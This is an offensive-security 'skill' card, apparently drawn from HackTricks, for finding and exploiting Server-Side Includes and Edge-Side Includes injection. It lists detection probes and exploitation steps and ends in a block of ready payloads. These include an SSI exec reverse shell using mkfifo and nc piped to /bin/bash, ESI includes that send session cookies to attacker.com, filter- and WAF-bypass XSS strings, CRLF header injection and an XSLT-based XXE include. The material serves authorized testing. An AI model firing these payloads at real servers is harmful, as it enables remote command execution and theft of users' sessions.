---
name: ssi-esi-injection
description: Server-Side Includes (SSI) and Edge-Side Includes (ESI) injection. Injecting SSI directives (<!--#exec-->, #include) or ESI tags (<esi:include>) that a web server or caching edge/CDN evaluates, reaching RCE, server-side file inclusion, SSRF, cache poisoning, or XSS. Triggers: .shtml handling, ESI-capable proxies (Varnish/Akamai/Fastly/Oracle), user input reflected into cacheable responses. Use when an upstream server or edge processor interprets include directives in the response body.
---

# ssi-esi-injection — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `server-side-inclusion-edge-side-inclusion-injection.md`

## Cards

<!-- card:server-side-inclusion-edge-side-inclusion-injection.md -->
### ▸ Server-Side Includes (SSI) / Edge-Side Includes (ESI) Injection
*source: `methodology/cards/vuln/server-side-inclusion-edge-side-inclusion-injection.md`*

# Server-Side Includes (SSI) / Edge-Side Includes (ESI) Injection

`pentesting-web/server-side-inclusion-edge-side-inclusion-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/server-side-inclusion-edge-side-inclusion-injection.md)

> Injecting SSI directives into server-rendered HTML yields command execution/file read, while injecting ESI tags into cache-processed content yields XSS, httpOnly-cookie theft, SSRF, open redirect and XXE.

## Fire when you see (fingerprints)
- files with .shtml / .shtm / .stm extensions (SSI enabled)
- response header Surrogate-Control: content="ESI/1.0" (ESI in use)
- caching/CDN layer in front (Varnish, Squid3, Fastly, Akamai, NodeJS esi/nodesi)
- user input reflected into cached HTML before delivery
- Apache httpd serving pages that may evaluate <!--#...--> directives


## Detection
- SSI: inject <!--#echo var="DATE_LOCAL" --> or <!--#printenv --> and check for evaluated output
- ESI basic: submit hell<!--esi-->o — if reflected as 'hello', ESI is processing
- ESI blind: <esi:include src=http://attacker.com> and watch for inbound request to attacker server
- Akamai: <esi:debug/> returns debug info in response
- brute-force detection wordlist: Auto_Wordlists/wordlists/ssi_esi.txt


## Exploitation
- SSI command exec: <!--#exec cmd="ls" --> ; reverse shell via mkfifo+nc one-liner
- SSI file inclusion: <!--#include virtual="/index.html" --> , <!--#include file=...> , CGI results, <!--#flastmod>
- ESI XSS: <esi:include src=http://attacker.com/xss.html> loads arbitrary content into response
- ESI cookie theft (bypass httpOnly): <esi:include src=http://attacker.com/?c=$(HTTP_COOKIE)> or $(HTTP_COOKIE{'JSESSIONID'})
- ESI reflect httpOnly cookie into page: <!--esi $(HTTP_COOKIE) --> + url_decode reflected XSS
- ESI private local file: <esi:include src="secret.txt"> (not LFI per se)
- ESI CRLF / header injection: <esi:include src="http://x%0d%0aX-Forwarded-For:%20127.0.0.1..."/>
- ESI open redirect: <!--esi $add_header('Location','http://attacker.com') -->
- ESI add response header to enable XSS despite Content-Type: <!--esi/$add_header('Content-Type','text/html')/-->
- ESI add request header: <esi:request_header name="User-Agent" value="12345"/>
- ESI+XSLT=XXE: <esi:include src="http://host/poc.xml" dca="xslt" stylesheet="http://host/poc.xsl"/> with XSLT DOCTYPE SYSTEM entity


## Escalation
- SSI -> RCE/reverse shell on the web server
- ESI -> reflected/stored XSS -> steal httpOnly session cookies (SOP/httpOnly bypass via server-side include)
- ESI -> SSRF (include arbitrary internal URL), subject to host allowlist per engine
- ESI+dca=xslt -> XXE (external entity file read/SSRF)
- ESI CRLF (CVE-2019-2438) via request_header value with embedded newline


## Bypasses
- Bypass client XSS filter with esi:vars: x=<esi:assign name=var1 value="'cript'"/><s<esi:vars name=$(var1)/>>alert()</s<esi:vars name=$(var1)/>>
- Bypass WAF by splitting tags with <!--esi-->: <scr<!--esi-->ipt>aler<!--esi-->t(1)</sc<!--esi-->ript>
- <img+src=x+on<!--esi-->error=ale<!--esi-->rt(1)>
- Multiple url_decode layers to control how many times you URL-encode the payload on the wire


## Payloads
```
<!--#exec cmd="mkfifo /tmp/foo;nc ATT PORT 0</tmp/foo|/bin/bash 1>/tmp/foo;rm /tmp/foo" -->
<esi:include src=http://attacker.com/?cookie=$(HTTP_COOKIE{'JSESSIONID'}) />
<!--esi/$url_decode('"><svg/onload=prompt(1)>')/-->
<esi:include src="http://host/poc.xml" dca="xslt" stylesheet="http://host/poc.xsl" />
<esi:include src="http://anything.com%0d%0aX-Forwarded-For:%20127.0.0.1%0d%0aJunkHeader:%20JunkValue/"/>
```


## Tools
- Auto_Wordlists ssi_esi.txt (brute-force detection list)
- Burp Collaborator / attacker server (blind ESI include confirmation)


## Notes
- GoSecure capability matrix by software — Includes/Vars/Cookies/Upstream-Headers-Required/Host-Allowlist: Squid3 (Y/Y/Y/Y/No), Varnish (Y/N/N/Y/Yes), Fastly (Y/N/N/N/Yes), Akamai ETS (Y/Y/Y/N/No), NodeJS esi (Y/Y/Y/N/No), NodeJS nodesi (Y/N/N/N/Optional)
- Vars support is what enables XSS-filter bypass; Host-Allowlist limits which hosts SSRF can reach
- ESI may be present even without the Surrogate-Control header — use blind detection


## Related
- xslt-server-side-injection-extensible-stylesheet-language-transformations.md
- CVE-2019-2438

---

